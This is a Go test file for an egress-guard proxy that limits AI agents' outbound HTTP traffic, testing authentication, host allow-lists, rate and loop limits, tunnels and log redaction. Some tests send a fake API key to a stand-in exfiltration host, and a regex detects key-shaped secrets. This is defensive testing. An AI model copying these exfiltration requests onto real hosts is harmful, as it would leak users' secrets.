package proxy

import (
	"bytes"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/kdsmith18542/agent-egress-guard/internal/audit"
	"github.com/kdsmith18542/agent-egress-guard/internal/policy"
)

func fakeKey(t *testing.T) string {
	t.Helper()
	b := make([]byte, 16)
	if _, err := rand.Read(b); err != nil {
		t.Fatal(err)
	}
	return "sk-faketest" + hex.EncodeToString(b)
}

// recorder is a local upstream that remembers everything it was sent.
type recorder struct {
	mu   sync.Mutex
	seen []string
}

func (rc *recorder) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	b, _ := io.ReadAll(r.Body)
	var sb strings.Builder
	sb.WriteString(r.Method + " " + r.URL.String() + "\n")
	_ = r.Header.Write(&sb)
	for name, vals := range r.Trailer {
		sb.WriteString("Trailer:" + name + ": " + strings.Join(vals, " ") + "\n")
	}
	sb.Write(b)
	rc.mu.Lock()
	rc.seen = append(rc.seen, sb.String())
	rc.mu.Unlock()
	_, _ = io.WriteString(w, "upstream-ok")
}

func (rc *recorder) all() string {
	rc.mu.Lock()
	defer rc.mu.Unlock()
	return strings.Join(rc.seen, "\n---\n")
}

func (rc *recorder) count() int {
	rc.mu.Lock()
	defer rc.mu.Unlock()
	return len(rc.seen)
}

type env struct {
	srv     *Server
	logPath string
	up      *recorder
	upURL   string
	client  *http.Client
}

func setup(t *testing.T, policyJSON string) *env {
	t.Helper()
	p, err := policy.Parse([]byte(policyJSON))
	if err != nil {
		t.Fatal(err)
	}
	up := &recorder{}
	ts := httptest.NewServer(up)
	t.Cleanup(ts.Close)

	logPath := filepath.Join(t.TempDir(), "session.jsonl")
	log, err := audit.Open(logPath)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := Start(Options{Policy: p, Session: "test", Token: "tok-" + hex.EncodeToString([]byte(t.Name())), Log: log})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = srv.Close(); _ = log.Close() })
	return &env{
		srv: srv, logPath: logPath, up: up, upURL: ts.URL,
		client: &http.Client{
			Timeout:   5 * time.Second,
			Transport: &http.Transport{Proxy: http.ProxyURL(srv.URL()), DisableKeepAlives: true},
		},
	}
}

func (e *env) do(t *testing.T, method, target, body string) (*http.Response, string) {
	t.Helper()
	var r io.Reader
	if body != "" {
		r = strings.NewReader(body)
	}
	req, err := http.NewRequest(method, target, r)
	if err != nil {
		t.Fatal(err)
	}
	resp, err := e.client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	return resp, string(b)
}

func (e *env) logText(t *testing.T) string {
	t.Helper()
	b, err := os.ReadFile(e.logPath)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

const testPolicy = `{
  "schema_version": "0.1.0",
  "policy_id": "policy:proxy-test",
  "name": "proxy test",
  "default_action": "deny",
  "destinations": [
    {"id": "local", "host": "127.0.0.1", "action": "allow"},
    {"id": "wild", "host": "*.wild.test", "action": "allow"}
  ],
  "limits": {
    "max_requests_per_minute": 1000,
    "max_concurrent_requests": 8,
    "max_total_requests": 1000,
    "max_retries_per_request": 1,
    "loop_window_seconds": 60,
    "loop_repeat_threshold": 3
  },
  "redaction": {
    "enabled": true,
    "patterns": [{"name": "fake-key", "regex": "sk-[A-Za-z0-9_-]{20,}", "action": "block"}],
    "headers": ["Authorization"],
    "body_scan": true
  },
  "audit": {"enabled": true, "body_mode": "none", "retention_days": 1}
}`

func TestListensOnLoopbackOnly(t *testing.T) {
	e := setup(t, testPolicy)
	host, _, err := net.SplitHostPort(e.srv.Addr())
	if err != nil {
		t.Fatal(err)
	}
	if ip := net.ParseIP(host); ip == nil || !ip.IsLoopback() {
		t.Fatalf("proxy listens on %s, want loopback", host)
	}
}

func TestAllowedRequestIsForwardedWithoutProxyCredentials(t *testing.T) {
	e := setup(t, testPolicy)
	resp, body := e.do(t, "GET", e.upURL+"/hello?x=1", "")
	if resp.StatusCode != 200 || body != "upstream-ok" {
		t.Fatalf("got %d %q", resp.StatusCode, body)
	}
	seen := e.up.all()
	if strings.Contains(strings.ToLower(seen), "proxy-authorization") || strings.Contains(seen, e.srv.opts.Token) {
		t.Fatal("proxy credentials leaked upstream")
	}
	if !strings.Contains(e.logText(t), `"decision":"allow"`) {
		t.Fatal("allow decision not logged")
	}
	if strings.Contains(e.logText(t), "x=1") {
		t.Fatal("query string must not be logged")
	}
}

func TestStreamedResponseIsNotHeldBack(t *testing.T) {
	e := setup(t, testPolicy)
	release := make(chan struct{})
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, "first\n")
		_ = http.NewResponseController(w).Flush()
		select {
		case <-release:
		case <-r.Context().Done():
		}
		_, _ = io.WriteString(w, "last\n")
	}))
	defer ts.Close()

	resp, err := e.client.Get(ts.URL + "/stream")
	if err != nil {
		t.Fatalf("no response while the upstream was still streaming: %v", err)
	}
	defer resp.Body.Close()
	first := make([]byte, len("first\n"))
	if _, err := io.ReadFull(resp.Body, first); err != nil || string(first) != "first\n" {
		t.Fatalf("first chunk not delivered while the stream was open: %q, %v", first, err)
	}
	close(release)
	rest, err := io.ReadAll(resp.Body)
	if err != nil || string(rest) != "last\n" {
		t.Fatalf("rest of the stream: %q, %v", rest, err)
	}
}

func TestRequestTrailersAreNotForwarded(t *testing.T) {
	e := setup(t, testPolicy)
	req, err := http.NewRequest("POST", e.upURL+"/trailer", strings.NewReader("body"))
	if err != nil {
		t.Fatal(err)
	}
	req.ContentLength = -1
	req.Trailer = http.Header{"X-Trailer": []string{"trailer-value"}}
	resp, err := e.client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 {
		t.Fatalf("got %d, want 200", resp.StatusCode)
	}
	if strings.Contains(e.up.all(), "trailer-value") {
		t.Fatal("request trailer was forwarded")
	}
}

func TestMissingOrWrongTokenIsRejected(t *testing.T) {
	e := setup(t, testPolicy)
	for name, u := range map[string]*url.URL{
		"no token":    {Scheme: "http", Host: e.srv.Addr()},
		"wrong token": {Scheme: "http", Host: e.srv.Addr(), User: url.UserPassword(ProxyUser, "wrong")},
	} {
		t.Run(name, func(t *testing.T) {
			c := &http.Client{Timeout: 5 * time.Second, Transport: &http.Transport{Proxy: http.ProxyURL(u)}}
			resp, err := c.Get(e.upURL + "/")
			if err != nil {
				t.Fatal(err)
			}
			resp.Body.Close()
			if resp.StatusCode != http.StatusProxyAuthRequired {
				t.Fatalf("got %d, want 407", resp.StatusCode)
			}
		})
	}
	if e.up.count() != 0 {
		t.Fatal("unauthenticated request reached upstream")
	}
}

func TestDeniedHostNeverReachesUpstream(t *testing.T) {
	e := setup(t, testPolicy)
	key := fakeKey(t)
	resp, body := e.do(t, "POST", "http://exfil.invalid/collect", `{"k":"`+key+`"}`)
	if resp.StatusCode != http.StatusForbidden || resp.Header.Get(ReasonHeader) == "" {
		t.Fatalf("got %d, reason %q", resp.StatusCode, resp.Header.Get(ReasonHeader))
	}
	if strings.Contains(body, key) || strings.Contains(e.logText(t), key) {
		t.Fatal("fake key appeared in the error or the log")
	}
	if e.up.count() != 0 {
		t.Fatal("denied request reached an upstream")
	}
}

func TestFakeSecretIsBlockedAndNeverLogged(t *testing.T) {
	e := setup(t, testPolicy)
	key := fakeKey(t)
	targets := []struct{ method, path, body string }{
		{"POST", "/notes", `{"note":"` + key + `"}`},
		{"GET", "/search?q=" + key, ""},
		{"GET", "/keys/" + key, ""},
	}
	for _, tc := range targets {
		resp, body := e.do(t, tc.method, e.upURL+tc.path, tc.body)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("%s %s: got %d, want 403", tc.method, tc.path, resp.StatusCode)
		}
		if strings.Contains(body, key) || strings.Contains(resp.Header.Get(ReasonHeader), key) {
			t.Fatal("fake key echoed in the error")
		}
	}
	if strings.Contains(e.up.all(), key) {
		t.Fatal("fake key reached the upstream")
	}
	logText := e.logText(t)
	if strings.Contains(logText, key) {
		t.Fatal("fake key written to the log")
	}
	if !strings.Contains(logText, "[REDACTED:fake-key]") {
		t.Fatal("expected the key-shaped path to be scrubbed in the log")
	}
}

func TestSecretInHeaderIsBlocked(t *testing.T) {
	e := setup(t, testPolicy)
	key := fakeKey(t)
	req, _ := http.NewRequest("GET", e.upURL+"/", nil)
	req.Header.Set("X-Api-Key", key)
	resp, err := e.client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden || strings.Contains(e.up.all(), key) {
		t.Fatalf("header secret not blocked: %d", resp.StatusCode)
	}
}

func TestLoopIsBlocked(t *testing.T) {
	e := setup(t, testPolicy)
	codes := []int{}
	for i := 0; i < 5; i++ {
		resp, _ := e.do(t, "POST", e.upURL+"/charge", `{"amount":1}`)
		codes = append(codes, resp.StatusCode)
	}
	want := []int{200, 200, 429, 429, 429}
	for i := range want {
		if codes[i] != want[i] {
			t.Fatalf("codes = %v, want %v", codes, want)
		}
	}
	if e.up.count() != 2 {
		t.Fatalf("upstream saw %d requests, want 2", e.up.count())
	}
	// A different request is not part of the loop.
	if resp, _ := e.do(t, "POST", e.upURL+"/charge", `{"amount":2}`); resp.StatusCode != 200 {
		t.Fatalf("different body should pass, got %d", resp.StatusCode)
	}
}

func TestPerMinuteAndTotalCaps(t *testing.T) {
	doc := strings.Replace(testPolicy, `"max_requests_per_minute": 1000`, `"max_requests_per_minute": 2`, 1)
	e := setup(t, doc)
	for i := 0; i < 2; i++ {
		if resp, _ := e.do(t, "GET", e.upURL+"/p"+strconv.Itoa(i), ""); resp.StatusCode != 200 {
			t.Fatalf("request %d: %d", i, resp.StatusCode)
		}
	}
	resp, _ := e.do(t, "GET", e.upURL+"/p9", "")
	if resp.StatusCode != http.StatusTooManyRequests || !strings.Contains(resp.Header.Get(ReasonHeader), "minute") {
		t.Fatalf("got %d %q", resp.StatusCode, resp.Header.Get(ReasonHeader))
	}

	doc = strings.Replace(testPolicy, `"max_total_requests": 1000`, `"max_total_requests": 1`, 1)
	e = setup(t, doc)
	e.do(t, "GET", e.upURL+"/a", "")
	if resp, _ := e.do(t, "GET", e.upURL+"/b", ""); resp.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("total cap: got %d", resp.StatusCode)
	}
}

func TestConnectTunnelAllowedAndDenied(t *testing.T) {
	e := setup(t, testPolicy)
	tlsUp := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, "tls-ok")
	}))
	defer tlsUp.Close()

	pool := tlsUp.Client().Transport.(*http.Transport).TLSClientConfig.RootCAs
	c := &http.Client{Timeout: 5 * time.Second, Transport: &http.Transport{
		Proxy:           http.ProxyURL(e.srv.URL()),
		TLSClientConfig: &tls.Config{RootCAs: pool},
	}}
	resp, err := c.Get(tlsUp.URL)
	if err != nil {
		t.Fatalf("allowed tunnel failed: %v", err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if string(b) != "tls-ok" {
		t.Fatalf("got %q", b)
	}

	// Denied host: the tunnel is refused before any connection is made.
	if _, err := c.Get("https://exfil.invalid/"); err == nil || !strings.Contains(err.Error(), "Forbidden") {
		t.Fatalf("denied tunnel: err = %v", err)
	}
	// A secret in the host name of a wildcard rule is refused too.
	if _, err := c.Get("https://" + fakeKey(t) + ".wild.test/"); err == nil || !strings.Contains(err.Error(), "Forbidden") {
		t.Fatalf("secret host: err = %v", err)
	}

	_ = e.srv.Close()
	logText := e.logText(t)
	if !strings.Contains(logText, `"kind":"connect"`) || !strings.Contains(logText, `"uninspected":true`) {
		t.Fatalf("connect not logged as uninspected: %s", logText)
	}
	if strings.Contains(logText, "sk-faketest") {
		t.Fatal("secret host name written to the log")
	}
}

func TestCloseEndsTunnelsAndListener(t *testing.T) {
	e := setup(t, testPolicy)
	// A raw upstream that never closes on its own.
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func() { _, _ = io.Copy(io.Discard, c) }()
		}
	}()

	conn, err := net.Dial("tcp", e.srv.Addr())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	req := "CONNECT " + ln.Addr().String() + " HTTP/1.1\r\nHost: " + ln.Addr().String() +
		"\r\nProxy-Authorization: Basic " + basic(e.srv.opts.Token) + "\r\n\r\n"
	if _, err := conn.Write([]byte(req)); err != nil {
		t.Fatal(err)
	}
	buf := make([]byte, 64)
	n, _ := conn.Read(buf)
	if !bytes.Contains(buf[:n], []byte("200")) {
		t.Fatalf("tunnel not established: %q", buf[:n])
	}

	done := make(chan struct{})
	go func() { _ = e.srv.Close(); close(done) }()
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("Close hung on an open tunnel")
	}
	_ = conn.SetReadDeadline(time.Now().Add(2 * time.Second))
	if _, err := conn.Read(buf); err == nil {
		t.Fatal("tunnel still open after Close")
	}
	if c, err := net.DialTimeout("tcp", e.srv.Addr(), time.Second); err == nil {
		c.Close()
		t.Fatal("listener still accepting after Close")
	}
}

func basic(token string) string {
	r, _ := http.NewRequest("GET", "http://x/", nil)
	r.SetBasicAuth(ProxyUser, token)
	return strings.TrimPrefix(r.Header.Get("Authorization"), "Basic ")
}
